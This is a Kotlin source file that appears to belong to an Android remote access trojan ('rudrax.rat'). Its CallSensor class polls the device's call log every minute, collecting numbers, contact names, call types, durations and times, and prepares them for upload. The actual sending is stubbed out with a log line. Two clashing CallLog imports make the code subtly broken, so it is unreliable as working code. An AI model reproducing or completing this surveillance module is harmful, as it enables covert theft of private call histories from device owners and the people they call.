package com.rudrax.rat.sensors

import android.content.Context
import android.database.Cursor
import android.provider.CallLog
import com.rudrax.rat.network.ApiClient
import com.rudrax.rat.network.CallLog
import com.rudrax.rat.network.SyncData
import kotlinx.coroutines.*
import java.text.SimpleDateFormat
import java.util.*

class CallSensor(private val context: Context, private val apiClient: ApiClient) {
    
    private val scope = CoroutineScope(Dispatchers.IO)
    private var isRunning = false
    
    fun start() {
        isRunning = true
        scope.launch {
            while (isActive && isRunning) {
                syncCallLogs()
                delay(60000) // Sync every minute
            }
        }
    }
    
    fun stop() {
        isRunning = false
        scope.cancel()
    }
    
    private suspend fun syncCallLogs() = withContext(Dispatchers.IO) {
        try {
            val cursor: Cursor? = context.contentResolver.query(
                CallLog.Calls.CONTENT_URI,
                arrayOf(
                    CallLog.Calls.NUMBER,
                    CallLog.Calls.CACHED_NAME,
                    CallLog.Calls.TYPE,
                    CallLog.Calls.DURATION,
                    CallLog.Calls.DATE
                ),
                null,
                null,
                CallLog.Calls.DATE + " DESC"
            )
            
            val calls = mutableListOf<CallLog>()
            val sdf = SimpleDateFormat("yyyy-MM-dd HH:mm:ss", Locale.getDefault())
            
            cursor?.use {
                while (it.moveToNext()) {
                    val number = it.getString(0) ?: continue
                    val name = it.getString(1)
                    val type = when (it.getInt(2)) {
                        CallLog.Calls.INCOMING_TYPE -> "incoming"
                        CallLog.Calls.OUTGOING_TYPE -> "outgoing"
                        CallLog.Calls.MISSED_TYPE -> "missed"
                        else -> "unknown"
                    }
                    val duration = it.getLong(3)
                    val date = it.getLong(4)
                    
                    calls.add(
                        CallLog(
                            number = number,
                            name = name,
                            type = type,
                            duration = duration,
                            timestamp = sdf.format(Date(date))
                        )
                    )
                }
            }
            
            if (calls.isNotEmpty()) {
                // Send via socket
                val prefs = context.getSharedPreferences("rudrax", Context.MODE_PRIVATE)
                val deviceId = prefs.getString("rudrax_device_id", "unknown") ?: "unknown"
                
                // In real implementation, would use SocketClient
                // For now, just log
                android.util.Log.d("CallSensor", "Synced ${calls.size} call logs")
            }
            
        } catch (e: Exception) {
            android.util.Log.e("CallSensor", "Error syncing calls", e)
        }
    }
}